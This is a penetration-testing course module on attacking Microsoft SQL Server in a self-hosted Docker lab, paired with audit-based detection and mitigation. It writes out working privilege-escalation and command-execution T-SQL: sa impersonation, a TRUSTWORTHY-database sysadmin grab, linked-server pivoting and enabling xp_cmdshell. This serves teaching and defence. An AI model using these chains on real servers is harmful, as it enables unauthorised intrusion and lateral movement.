# Microsoft SQL Attacks

Course: PEN-300, Module 15 · Level 300 · Follows Module 14 (Linux lateral movement) and precedes
Module 16 (Active Directory exploitation). Assumes you can already enumerate a network, read and write
basic T-SQL, and have landed either a set of SQL credentials or a shell adjacent to a database server by
whatever means earlier modules taught. This module is about what a Microsoft SQL Server instance *is* to
an attacker: not just a data store, but an application server with its own identity model, its own trust
relationships between databases and between servers, and a built-in path to operating-system command
execution. Module 16 then uses the same instances as a pivot into Active Directory.

Microsoft SQL Server (MSSQL) sits at the centre of most Windows enterprises, and it is attacked less for
its rows than for *what the service account can do* and *what other servers trust it*. Three facts drive
everything in this module. First, MSSQL has two layers of principals — server **logins** and database
**users** — and permissions on either layer can be escalated into the other through impersonation and
"trustworthy" databases. Second, instances **link to each other** (linked servers) and those links carry
a fixed credential, so one compromised instance becomes a credentialed jump host into the next. Third,
`xp_cmdshell` and its cousins turn a `sysadmin` login into OS command execution under the service
account. A single low-privilege application login, of the kind you routinely recover from SQL injection
or a leaked config file, is frequently enough to walk that whole chain to `NT AUTHORITY\SYSTEM` on one
box and then onward across a trust mesh.

Because PEN-300 is a detection-aware course, this module is **build-then-detect**. You stand up one or
two MSSQL instances *you own* in local Docker, practise every technique against your own instances, and
then switch to the blue team: you configure **SQL Server Audit**, turn on **failed-login auditing** and
**`xp_cmdshell` / configuration logging**, re-run each attack, and confirm the telemetry fires. The
deliverable is a map from each offensive action to the audit record that catches it.

**Honesty up front.** The lab runs the official `mcr.microsoft.com/mssql/server:2022-CU13-ubuntu-22.04`
image, which means SQL Server **on Linux**, and you must set `ACCEPT_EULA=Y` — accepting Microsoft's
licence is a precondition of running the image at all, and we cannot abstract that away. Two instances
want real memory (SQL Server's documented minimum is 2 GB each; budget ~4-6 GB for the pair). Two
behaviours differ from Windows and are flagged where they matter: `xp_cmdshell` executes as the Linux
`mssql` service account (not `NT AUTHORITY\SYSTEM`), and because there is no Active Directory here we use
**SQL logins**, so the Windows/Kerberos "double-hop" delegation story for linked servers is described but
exercised only through SQL-login mappings. Everything else — discovery, impersonation, trustworthy-DB
escalation, linked-server traversal, OS command execution, and the full audit pipeline — reproduces
faithfully on the pinned image.

## Learning objectives

By the end of this module you should be able to:

1. **Discover and authenticate** to MSSQL instances — find the listener, enumerate the version and
   instance metadata, and authenticate with SQL logins (and explain where Windows authentication would
   fit), then establish *who you are* and *what you can do* with the server/database principal model.
2. Identify and exploit the two main **privilege-escalation paths inside an instance**: login
   **impersonation** (`IMPERSONATE` / `EXECUTE AS LOGIN`) and the **trustworthy-database** escalation
   (a `db_owner` in a `TRUSTWORTHY ON` database owned by a sysadmin), reasoning about why each works at
   the token level.
3. Traverse **linked servers**: enumerate `sys.servers`, run queries and procedures on a linked instance
   with `OPENQUERY` and `EXEC ... AT`, and chain `rpc out` + a privileged remote-login mapping into code
   execution on the remote instance — the database-layer analogue of lateral movement.
4. Achieve **OS command execution** from a `sysadmin` login via `xp_cmdshell` (enabling it through
   `sp_configure`), and name the lower-profile alternatives (`sp_OACreate`/OLE automation, CLR assemblies,
   SQL Agent jobs) and their trade-offs.
5. For every technique above, **build the detection**: a SQL Server Audit server/database specification
   that records impersonation, role changes, linked-server/object changes, configuration changes and
   failed logins; `xp_cmdshell` execution logging; and error-log review — and read the resulting audit
   files back with `sys.fn_get_audit_file`.
6. Map each action to its **MITRE ATT&CK** technique (notably T1190 and T1059) and write the
   corresponding **mitigation**: least privilege, disabling `xp_cmdshell`, removing `TRUSTWORTHY`, and
   hardening linked-server login mappings.

## Background

### Two layers of identity: logins and users

Every MSSQL authorisation decision turns on the distinction between a **login** (a server-level
principal, in `sys.server_principals`, used to *connect*) and a **database user** (a database-level
principal, in `sys.database_principals`, that a login maps into once it `USE`s a database). Server roles
such as `sysadmin` sit at the login layer; database roles such as `db_owner` sit at the user layer. The
whole art of in-instance privilege escalation is moving a principal you control from a weak position on
one layer to a strong position on the other.

```
   CONNECT                       USE AppDB
 ┌─────────┐   login maps to   ┌──────────────┐    fixed server roles: sysadmin, securityadmin, ...
 │ LOGIN   │ ───────────────▶  │ DATABASE USER │    fixed db roles:     db_owner, db_datareader, ...
 │ app_user│                   │   app_user    │
 └─────────┘                   └──────────────┘
  server scope                  database scope
  sys.server_principals         sys.database_principals
  sys.server_permissions        sys.database_permissions
```

A `sysadmin` login can do anything on the instance, including run OS commands; a plain login that maps to
a `db_owner` user in one database looks harmless — until that database is `TRUSTWORTHY` and owned by a
sysadmin, at which point `db_owner` is a direct route to `sysadmin`. Keep the two layers separate in your
head and always answer, on first contact: *what is my login's server role, and what is my user's database
role in every database I can touch?*

Your orientation queries:

```sql
SELECT SYSTEM_USER AS login_name, USER_NAME() AS db_user, @@VERSION AS version;
SELECT IS_SRVROLEMEMBER('sysadmin') AS is_sysadmin;             -- 1 = game over already
SELECT name, type_desc, is_disabled FROM sys.server_principals;  -- who else can log in
SELECT name, is_trustworthy_on, SUSER_SNAME(owner_sid) AS owner  -- the trustworthy map
  FROM sys.databases;
SELECT * FROM sys.servers;                                       -- linked servers (srvid > 0)
```

### Impersonation and the `EXECUTE AS` token

`EXECUTE AS` makes the current session *run as another principal*, pushing a new execution context onto a
stack that `REVERT` pops. Two forms matter:

- `EXECUTE AS LOGIN = 'sa'` — switch the *server* context to another login. You can do this only if you
  hold the `IMPERSONATE` permission on that login (or `IMPERSONATE ANY LOGIN`, or are already sysadmin).
  A single `GRANT IMPERSONATE ON LOGIN::[sa] TO [svc_reports]` — a plausible "let the reporting service
  act as the owner" misconfiguration — hands `svc_reports` the entire instance.
- `EXECUTE AS OWNER` on a stored procedure/module — the module runs as its owner rather than its caller.
  Harmless on its own; the escalation comes when it is combined with `TRUSTWORTHY` (below).

```sql
SELECT g.permission_name, pr.name AS grantee, pe.name AS on_principal
FROM sys.server_permissions g
JOIN sys.server_principals pr ON g.grantee_principal_id = pr.principal_id
JOIN sys.server_principals pe ON g.grantor_principal_id = pe.principal_id
WHERE g.permission_name = 'IMPERSONATE';          -- who can impersonate whom
```

### The trustworthy-database escalation

By default a database's execution context is sandboxed: code that runs `EXECUTE AS` inside a database
cannot reach *outside* the database (its token is not honoured at server scope). Setting a database
`TRUSTWORTHY ON` removes that boundary — now a module running as a database principal whose owner is a
**sysadmin** has a token honoured server-wide. The classic chain:

```
db_owner in a database that is TRUSTWORTHY ON and owned by a sysadmin (e.g. sa)
        │  create a procedure WITH EXECUTE AS OWNER
        ▼
procedure runs as dbo  ── dbo maps to sa (sysadmin) because sa owns the DB ──┐
        │                                                                     │ TRUSTWORTHY => token
        ▼                                                                     │ honoured at server scope
ALTER SERVER ROLE sysadmin ADD MEMBER [app_user];   ◀─────────────────────────┘
```

`TRUSTWORTHY` is set automatically when a database is **restored or attached** from another server (a
very common real-world source of this misconfiguration) and is a frequent finding. The query to hunt it
is in the orientation block above: any row with `is_trustworthy_on = 1` whose `owner` is a sysadmin is an
escalation primitive for anyone who is `db_owner` there.

### Linked servers: a credentialed jump host

A **linked server** is a persistent definition that lets one instance query another (SQL Server, or
anything with an OLE DB/ODBC provider). Crucially, a linked server carries a **login mapping** that says
"when principal X here runs a remote query, authenticate to the remote server as Y". When Y is privileged
(a sysadmin on the remote), *anyone who can use the link inherits that privilege remotely* — no remote
credentials required. Two execution styles:

```sql
-- read-only pass-through query, runs on the remote instance:
SELECT * FROM OPENQUERY([LINK_SECONDARY], 'SELECT SYSTEM_USER, IS_SRVROLEMEMBER(''sysadmin'')');

-- arbitrary statement/procedure on the remote instance (needs "rpc out" on the link):
EXEC ('EXEC sp_configure ''show advanced options'',1; RECONFIGURE;') AT [LINK_SECONDARY];
```

Links can be **chained** — A links to B links to C — letting you reach instances you cannot route to
directly, and you can re-enter the origin to escalate. On Windows with Active Directory the interesting
case is Kerberos **double-hop**: a link configured to use the *caller's* Windows identity, which fails on
the second hop unless delegation is configured. We have no AD in this lab, so the lab uses SQL-login
mappings (the other, equally common, real-world configuration); the double-hop story is described here and
in the pitfalls so you recognise it in the field.

```
 ┌───────────┐  linked server LINK_SECONDARY        ┌─────────────┐
 │ sql-primary│  (rpc out = true, remote login = sa)│ sql-secondary│
 │  you are   │ ───────────────────────────────────▶│  you arrive  │
 │  app_user  │   OPENQUERY / EXEC ... AT            │  as sa       │
 └───────────┘                                       └─────────────┘
```

### OS command execution from the database

A `sysadmin` has several routes off the database and onto the OS:

- **`xp_cmdshell`** — the direct one: spawns a shell and returns stdout. Disabled by default; a sysadmin
  re-enables it with `sp_configure`. On Windows it runs as the SQL Server service account (often a domain
  account, sometimes `LocalSystem`); **on Linux it runs as the `mssql` user** — a real but less powerful
  context, which is the honest caveat of running the lab on the Linux image.
- **OLE Automation (`sp_OACreate`/`sp_OAMethod`)** — instantiate COM objects (e.g. `WScript.Shell`) to
  run commands; Windows-only and also gated behind `sp_configure`.
- **CLR assemblies** — load a .NET assembly (`CREATE ASSEMBLY`) exposing a method that shells out;
  stealthier than `xp_cmdshell` because no `sp_configure` toggle is logged, but requires `UNSAFE`
  assembly permission or `TRUSTWORTHY`.
- **SQL Server Agent jobs** — schedule a `CmdExec` or PowerShell job step; runs under the Agent service
  account. (SQL Agent is not enabled on the Linux image by default — noted as a gap.)

The lab exercises `xp_cmdshell` in full and describes the rest, because `xp_cmdshell` is the one that
reproduces on the pinned Linux image and because its `sp_configure` toggle is a gift to defenders.

### Where the audit trail lives

MSSQL gives defenders three overlapping sources, all of which this module builds and reads:

```
SQL Server Audit   -> server & database AUDIT SPECIFICATIONS write .sqlaudit files
                      (read back with sys.fn_get_audit_file). The primary, structured source.
Login auditing     -> instance setting; failed/both logins land in the ERRORLOG.
ERRORLOG           -> /var/opt/mssql/log/errorlog on Linux; read with xp_readerrorlog /
                      sp_readerrorlog. Carries login failures and every sp_configure change
                      ("Configuration option 'xp_cmdshell' changed from 0 to 1").
```

## Technique walkthroughs

Each technique states **what** it does, **why it works**, the commands, the **expected artefact**, and
the 300-level honesty about limits. Unless noted, you start as the low-privilege `app_user` on
`sql-primary`, holding only credentials of the kind you would recover from SQL injection or a config leak.

### 1. Discovery and authentication

**What.** Find the instance, fingerprint it, and establish your principal's position.

**Why it works.** MSSQL listens on TCP **1433** by default (named instances also answer the SQL Server
**Browser** on UDP 1434, which reveals instance names and ports). Version and metadata are readable by
any authenticated login, and your own effective rights are always introspectable — the server will
happily tell you what you are.

```bash
# find and fingerprint (from the attacker/client box)
nmap -Pn -p1433 --script ms-sql-info,ms-sql-ntlm-info 10.0.0.10        # version, instance, NetBIOS

# authenticate with Impacket (SQL auth) and get an interactive SQL shell
mssqlclient.py 'app_user:AppUserP@ss!@sql-primary' -port 1433         # -windows-auth for AD/NTLM

# or with sqlcmd (mssql-tools18; -C trusts the self-signed dev cert, -N encrypts)
sqlcmd -S sql-primary -U app_user -P 'AppUserP@ss!' -C -N
```

```sql
SELECT @@VERSION;                                   -- edition, build, OS
SELECT SYSTEM_USER, IS_SRVROLEMEMBER('sysadmin');   -- who am I, am I already sysadmin (0 = no)
SELECT name, is_trustworthy_on, SUSER_SNAME(owner_sid) FROM sys.databases;
SELECT * FROM sys.servers WHERE is_linked = 1;      -- linked servers to traverse
```

**Expected artefact.** Each connection attempt is a login event; with login auditing on, successes and
failures land in the ERRORLOG and the audit file. A credential-spray shows up as a burst of
`FAILED_LOGIN` events against many names — the signature the detection half watches for.

**Limit / honesty.** `ms-sql-ntlm-info` and Windows-auth enumeration assume an NTLM/AD context; against
the Linux lab instances you authenticate with SQL logins, so treat that script output as what you'd see
in the field, not in the lab.

### 2. Privilege escalation via impersonation (`EXECUTE AS LOGIN`)

**What.** Switch your server context to a more privileged login you are permitted to impersonate.

**Why it works.** If you hold `IMPERSONATE` on a login (or `IMPERSONATE ANY LOGIN`), `EXECUTE AS LOGIN`
assumes that login's full server context until you `REVERT`. Granting impersonation of a sysadmin is a
common "service needs to act as the owner" shortcut, and it is total.

```sql
-- as svc_reports, which was granted IMPERSONATE ON LOGIN::[sa]
SELECT SYSTEM_USER, IS_SRVROLEMEMBER('sysadmin');   -- svc_reports, 0
EXECUTE AS LOGIN = 'sa';
SELECT SYSTEM_USER, IS_SRVROLEMEMBER('sysadmin');   -- sa, 1   <- now sysadmin
-- ... do privileged work here ...
REVERT;
```

Hunt for the grant before you use it:

```sql
SELECT pr.name AS can_impersonate, pe.name AS as_login
FROM sys.server_permissions p
JOIN sys.server_principals pr ON p.grantee_principal_id = pr.principal_id
JOIN sys.server_principals pe ON p.major_id = pe.principal_id
WHERE p.permission_name = 'IMPERSONATE';
```

**Expected artefact.** Impersonation raises events in the `SERVER_PRINCIPAL_IMPERSONATION_GROUP`; the
audit record names both the original and the impersonated principal — one of the cleanest detections in
MSSQL.

**Limit / honesty.** You can only impersonate where the grant exists; absent `IMPERSONATE`/sysadmin,
`EXECUTE AS LOGIN` fails outright. Chaining (impersonate A, who can impersonate B) works but every hop is
audited.

### 3. Privilege escalation via a trustworthy database

**What.** Use `db_owner` in a `TRUSTWORTHY ON` database owned by a sysadmin to add yourself to the
`sysadmin` server role.

**Why it works.** See Background: `TRUSTWORTHY` lets a module running as the sysadmin-owned `dbo` carry a
server-scoped token, so a procedure you create `WITH EXECUTE AS OWNER` can run server-level statements.

```sql
-- as app_user, which is db_owner in SalesDB (TRUSTWORTHY ON, owned by sa)
USE SalesDB;
GO
CREATE OR ALTER PROCEDURE dbo.usp_escalate WITH EXECUTE AS OWNER AS
BEGIN
    ALTER SERVER ROLE sysadmin ADD MEMBER [app_user];   -- runs as dbo => sa
END;
GO
EXEC dbo.usp_escalate;
GO
SELECT IS_SRVROLEMEMBER('sysadmin');                    -- 1  <- app_user is now sysadmin
```

**Expected artefact.** The membership change raises `SERVER_ROLE_MEMBER_CHANGE_GROUP`; the procedure
creation raises a schema/object change in `SalesDB`. The `is_trustworthy_on` flag itself is a standing
misconfiguration a defender can simply query for.

**Limit / honesty.** Requires both `TRUSTWORTHY ON` *and* a sysadmin owner *and* your `db_owner`
membership — all three. Remove any one (own the DB as a non-sysadmin, or turn `TRUSTWORTHY` off) and the
escalation dies, which is exactly the mitigation.

### 4. Linked-server traversal

**What.** Enumerate and operate on a linked instance, inheriting the link's remote-login privilege.

**Why it works.** The link's login mapping authenticates your remote queries as a privileged remote
principal. With `rpc out` enabled you can execute arbitrary statements (not just `SELECT`) on the remote.

```sql
-- enumerate links and prove the remote identity
SELECT srvname, rmtuser, srvproduct FROM master.sys.sysservers WHERE srvid > 0;
SELECT * FROM OPENQUERY([LINK_SECONDARY], 'SELECT SYSTEM_USER, IS_SRVROLEMEMBER(''sysadmin'')');
-- -> sa, 1 : the link lands us as sysadmin on sql-secondary

-- run statements on the remote (rpc out must be true on the link)
EXEC ('SELECT name FROM sys.databases;') AT [LINK_SECONDARY];
EXEC ('EXEC sp_configure ''show advanced options'',1; RECONFIGURE;
       EXEC sp_configure ''xp_cmdshell'',1; RECONFIGURE;
       EXEC xp_cmdshell ''id'';') AT [LINK_SECONDARY];        -- OS command on the REMOTE box
```

Chaining: if `sql-secondary` itself links onward, nest `OPENQUERY` or issue `EXEC(...) AT` from within an
`EXEC(...) AT`, walking the mesh to instances you cannot reach on the network.

**Expected artefact.** On `sql-primary`, creating the link raised `SERVER_OBJECT_CHANGE_GROUP`. On
`sql-secondary`, the inbound remote work appears as sessions/queries authenticated as the mapped login,
and any config change / `xp_cmdshell` fires that instance's own audit and errorlog. Correlating the two
instances' logs reconstructs the pivot.

**Limit / honesty.** `OPENQUERY` runs under the remote mapping; a read-only mapping limits you to
`SELECT`. `rpc out` must be enabled for `EXEC ... AT`. On Linux, linked servers to SQL Server use the
`MSOLEDBSQL` provider; provider availability is the single most fiddly part of the Linux lab — if a hop
errors, see the lab's troubleshooting note. The Kerberos double-hop case does not arise with SQL-login
mappings.

### 5. OS command execution with `xp_cmdshell`

**What.** From a `sysadmin` context, enable and run `xp_cmdshell` to execute OS commands.

**Why it works.** `xp_cmdshell` is an extended stored procedure that shells out and streams stdout back
as a result set. It is disabled by default; a sysadmin flips it on via `sp_configure` (which first needs
`show advanced options`).

```sql
-- you are sysadmin now (via technique 2, 3, or 4)
EXEC sp_configure 'show advanced options', 1; RECONFIGURE;
EXEC sp_configure 'xp_cmdshell', 1;          RECONFIGURE;
EXEC xp_cmdshell 'whoami';                    -- on Linux: 'mssql'
EXEC xp_cmdshell 'id; uname -a';
-- be a good guest: turn it back off when done
EXEC sp_configure 'xp_cmdshell', 0;          RECONFIGURE;
```

Lower-profile alternatives to know (see Background): `sp_OACreate` OLE automation (Windows), a CLR
assembly with an `UNSAFE` shell method, or a SQL Agent `CmdExec` job — each trades the loud `sp_configure`
toggle for a different, sometimes quieter, requirement.

**Expected artefact.** The `sp_configure` change is written to the **ERRORLOG**
(`Configuration option 'xp_cmdshell' changed from 0 to 1`) and, if you audit configuration, to the audit
file; the *execution* of `xp_cmdshell` can be captured by a database audit specification on `EXECUTE` of
the object in `master`. On Linux the spawned process is a child of `sqlservr` running as `mssql`.

**Limit / honesty.** Requires sysadmin — `xp_cmdshell` is not a privilege-escalation primitive by itself,
it is the payoff after one of techniques 2-4. On Linux the execution context is the unprivileged `mssql`
user, so it is a foothold on the host, not instant root; privilege escalation on the host is a separate
(Module 09) problem. The `sp_configure` toggle is inherently noisy — hence the stealthier alternatives.

## Tools reference

Pin and record the exact versions you install (the lab's `Dockerfile` installs these; note what
`mssqlclient.py -h` and `sqlcmd -?` report).

| Tool | Purpose | One-line example |
|------|---------|------------------|
| `nmap` + `ms-sql-*` NSE | Discover/fingerprint instances | `nmap -Pn -p1433 --script ms-sql-info <host>` |
| Impacket `mssqlclient.py` | Interactive SQL shell; `enable_xp_cmdshell`, `EXEC ... AT`, impersonation | `mssqlclient.py user:pass@host -port 1433` |
| `sqlcmd` (mssql-tools18) | Official CLI client | `sqlcmd -S host -U sa -P '...' -C -N -Q 'SELECT @@VERSION'` |
| `sp_configure` | Toggle advanced options / `xp_cmdshell` | `EXEC sp_configure 'xp_cmdshell',1; RECONFIGURE;` |
| `OPENQUERY` / `EXEC ... AT` | Query/execute on a linked server | `SELECT * FROM OPENQUERY([LINK],'SELECT SYSTEM_USER')` |
| `EXECUTE AS` / `REVERT` | Impersonate a login/user context | `EXECUTE AS LOGIN='sa'; ... ; REVERT;` |
| `sys.fn_get_audit_file` | Read SQL Server Audit `.sqlaudit` files | `SELECT * FROM sys.fn_get_audit_file('/var/opt/mssql/audit/*.sqlaudit',DEFAULT,DEFAULT)` |
| `xp_readerrorlog` / `sp_readerrorlog` | Read the ERRORLOG (logins, config changes) | `EXEC xp_readerrorlog 0,1,N'login'` |
| PowerUpSQL (reference) | Windows-side MSSQL discovery/escalation toolkit | `Invoke-SQLEscalatePriv` (described, not run in the Linux lab) |

## Common pitfalls

- **Confusing the two identity layers.** `db_owner` is *not* `sysadmin`; being `dbo` in a database does
  nothing at server scope — *unless* the database is `TRUSTWORTHY` and sysadmin-owned. Always query both
  `IS_SRVROLEMEMBER` and your database role membership before concluding you're stuck.
- **Forgetting `REVERT`.** Impersonation stacks; leaving contexts on the stack produces confusing results
  and leaves a longer audit trail. `REVERT` after every `EXECUTE AS`.
- **Assuming `xp_cmdshell` means SYSTEM.** True on many Windows deployments; on the Linux image it is the
  unprivileged `mssql` user. Check `whoami`/`id` before planning host actions.
- **Treating linked-server reads as writes.** `OPENQUERY` runs under the remote login mapping; if that
  mapping is read-only, you get `SELECT` and nothing more. You need `rpc out` *and* a privileged mapping
  for `EXEC ... AT` to do damage.
- **Expecting Windows-only features on Linux.** OLE automation (`sp_OACreate`) and SQL Server Agent are
  Windows/opt-in; the `ms-sql-ntlm-info` enumeration assumes NTLM. The lab flags each gap rather than
  faking it.
- **Trusting the self-signed cert silently.** The dev image uses a self-signed TLS cert; `sqlcmd` 18+
  encrypts by default and will refuse to connect without `-C` (trust) / `-N` (encrypt). This trips up the
  first connection every time.
- **Leaving the instance dirty.** Turn `xp_cmdshell` back off, `REVERT` contexts, drop the escalation
  procedure, and `docker compose down -v` to reset. Benign or not, clean up.

## Key takeaways

- MSSQL is an application server with two principal layers (logins/server roles and users/database
  roles); privilege escalation is almost always about moving between those layers.
- The two in-instance escalation primitives to master are **impersonation** (`IMPERSONATE` +
  `EXECUTE AS LOGIN`) and the **trustworthy-DB** chain (`db_owner` in a `TRUSTWORTHY ON`, sysadmin-owned
  database → `ALTER SERVER ROLE sysadmin ADD MEMBER`). Both are standing misconfigurations you can simply
  query for.
- **Linked servers are credentialed jump hosts**: the login mapping lets you inherit a privileged remote
  identity with `OPENQUERY` (read) and, with `rpc out`, `EXEC ... AT` (execute) — and they chain.
- **`xp_cmdshell` is the payoff, not the exploit**: it needs sysadmin and a noisy `sp_configure` toggle;
  on Linux it runs as the unprivileged `mssql` user. Know the quieter alternatives (OLE, CLR, Agent).
- Every step above has a **named SQL Server Audit action group**; the whole attack is observable if the
  defender turns auditing on, and the `sp_configure`/`TRUSTWORTHY`/linked-server state is queryable even
  without it.

## Further reading

- MITRE ATT&CK — T1190 Exploit Public-Facing Application, T1059 Command and Scripting Interpreter,
  T1078 Valid Accounts, T1210 Exploitation of Remote Services:
  https://attack.mitre.org/techniques/T1190/ and https://attack.mitre.org/techniques/T1059/
- Microsoft Learn — *SQL Server Audit (Database Engine)*, *CREATE SERVER AUDIT*, *sys.fn_get_audit_file*,
  *EXECUTE AS*, *sp_configure (xp_cmdshell)*, *Linked Servers*, and *SQL Server on Linux*:
  https://learn.microsoft.com/sql/relational-databases/security/auditing/sql-server-audit-database-engine
- Microsoft Learn — *Run SQL Server container images with Docker* (image tags, `ACCEPT_EULA`, memory
  requirements): https://learn.microsoft.com/sql/linux/sql-server-linux-docker-container-deployment
- OWASP — *Testing for SQL Server* and SQL injection to RCE references:
  https://owasp.org/www-project-web-security-testing-guide/
- PowerUpSQL wiki (NetSPI) — the canonical Windows-side MSSQL attack methodology, for the AD/Windows
  context this Linux lab cannot reproduce: https://github.com/NetSPI/PowerUpSQL/wiki

## Detection and mitigation

This is the build-then-detect half, written as the deliverable you hand a blue team: for each offensive
action, the specific telemetry that catches it, the SQL Server Audit action group (or errorlog query)
that surfaces it, and the MITRE ATT&CK technique it maps to. You build all of this in the lab's
`sql/detections.sql` and read it back with `sys.fn_get_audit_file`.

### SQL Server Audit: the structured source

A **server audit** defines *where* records go (here, files under `/var/opt/mssql/audit`); a **server
audit specification** and **database audit specifications** define *what* is recorded, as named action
groups. The high-value groups for this module:

```sql
CREATE SERVER AUDIT [Audit-PEN300]
    TO FILE (FILEPATH = '/var/opt/mssql/audit/', MAXSIZE = 50 MB)
    WITH (ON_FAILURE = CONTINUE);
ALTER SERVER AUDIT [Audit-PEN300] WITH (STATE = ON);

CREATE SERVER AUDIT SPECIFICATION [Spec-Server-PEN300]
FOR SERVER AUDIT [Audit-PEN300]
    ADD (FAILED_LOGIN_GROUP),                        -- credential spray / brute force  (T1110)
    ADD (SUCCESSFUL_LOGIN_GROUP),                    -- valid-account use               (T1078)
    ADD (SERVER_PRINCIPAL_IMPERSONATION_GROUP),      -- EXECUTE AS LOGIN                 (technique 2)
    ADD (SERVER_ROLE_MEMBER_CHANGE_GROUP),           -- ALTER SERVER ROLE sysadmin ADD   (techniques 2/3)
    ADD (SERVER_OBJECT_CHANGE_GROUP),                -- linked-server create/alter       (technique 4)
    ADD (SERVER_STATE_CHANGE_GROUP),                 -- service state changes
    ADD (AUDIT_CHANGE_GROUP),                         -- tampering with the audit itself  (T1562)
    ADD (DBCC_GROUP)
WITH (STATE = ON);
```

Read it back:

```sql
SELECT event_time, action_id, succeeded, server_principal_name,
       target_server_principal_name, database_name, object_name, statement
FROM sys.fn_get_audit_file('/var/opt/mssql/audit/*.sqlaudit', DEFAULT, DEFAULT)
ORDER BY event_time DESC;
```

| Offensive action | Detection (audit group / source) | ATT&CK |
|------------------|----------------------------------|--------|
| Credential spray / failed auth | `FAILED_LOGIN_GROUP` + ERRORLOG "Login failed" | T1110 / T1190 |
| Using recovered creds | `SUCCESSFUL_LOGIN_GROUP` | T1078 |
| `EXECUTE AS LOGIN = 'sa'` | `SERVER_PRINCIPAL_IMPERSONATION_GROUP` (names both principals) | T1134 |
| Add self to `sysadmin` (trustworthy or impersonation) | `SERVER_ROLE_MEMBER_CHANGE_GROUP` | T1098 |
| Create/alter linked server | `SERVER_OBJECT_CHANGE_GROUP` | T1210 |
| Enable `xp_cmdshell` (`sp_configure`) | ERRORLOG config-change line; DB audit on object | T1059 / T1562.001 |
| Run `xp_cmdshell` | DB audit spec: `EXECUTE` on the object in `master` | T1059 |

### xp_cmdshell and configuration logging

The `sp_configure` toggle is always written to the ERRORLOG; the *execution* needs a database audit
specification. Both are built in `detections.sql`:

```sql
-- the config change (always logged to errorlog; read it directly)
EXEC xp_readerrorlog 0, 1, N'xp_cmdshell';   -- "Configuration option 'xp_cmdshell' changed from 0 to 1"

-- audit the EXECUTE of xp_cmdshell itself
USE master;
CREATE DATABASE AUDIT SPECIFICATION [Spec-DB-xpcmd]
FOR SERVER AUDIT [Audit-PEN300]
    ADD (EXECUTE ON OBJECT::dbo.xp_cmdshell BY public)
WITH (STATE = ON);
```

### Failed-login monitoring

Set login auditing to capture failures (or both) and alert on bursts:

```sql
-- instance setting: 1=failures, 2=successes, 3=both (requires a restart to take effect)
-- also read live from the errorlog:
EXEC xp_readerrorlog 0, 1, N'Login failed';
```

`FAILED_LOGIN_GROUP` in the audit is the structured equivalent; a spike of failures across many login
names from one source is the spray/brute-force signature (T1110) and often the first sign of the whole
chain (T1190).

### Mitigations

- **Least privilege, both layers.** Application logins get only the database roles they need; never
  `sysadmin`, never blanket `db_owner`. Remove `IMPERSONATE`/`IMPERSONATE ANY LOGIN` grants unless a
  concrete need is documented — they are the technique-2 primitive.
- **Eliminate `TRUSTWORTHY`.** `ALTER DATABASE [X] SET TRUSTWORTHY OFF` on everything that doesn't
  genuinely require it (it is set on restore/attach, so re-check after every migration). Where
  cross-database/server trust is truly needed, prefer **module signing** over `TRUSTWORTHY`. Query
  `sys.databases.is_trustworthy_on` continuously. This kills technique 3.
- **Keep `xp_cmdshell` disabled** (the default) and OLE automation off; alert on any `sp_configure` change
  via the ERRORLOG / audit. Prefer a least-privilege service account so that even if command execution is
  reached (T1059), the blast radius is contained — on Linux keep `mssql` unprivileged.
- **Harden linked servers.** Avoid fixed privileged remote-login mappings; map remote logins to a
  least-privilege account, disable `rpc out` unless required, and inventory `sys.servers` regularly. This
  defangs technique 4's inherited-privilege pivot (T1210).
- **Turn auditing on and ship it off-box.** Enable the server/database audit specifications above, set
  login auditing to failures-or-both, and forward audit files and the ERRORLOG to a SIEM so local tampering
  (the `AUDIT_CHANGE_GROUP` is itself audited, T1562.001) cannot erase the record.
- **Reduce exposure (T1190).** Don't expose 1433 to untrusted networks, patch the engine, and fix the
  upstream SQL-injection/credential-leak that hands over `app_user` in the first place — the attack chain
  in this module presumes that initial foothold.

The through-line for the report: a single low-privilege MSSQL login escalates to OS command execution and
lateral movement through *configuration*, not memory corruption — impersonation grants, trustworthy
databases, and privileged linked-server mappings. A defender who removes those three standing
misconfigurations, keeps `xp_cmdshell` off, and turns on the handful of audit groups above both *prevents*
most of the chain and *observes* the rest.
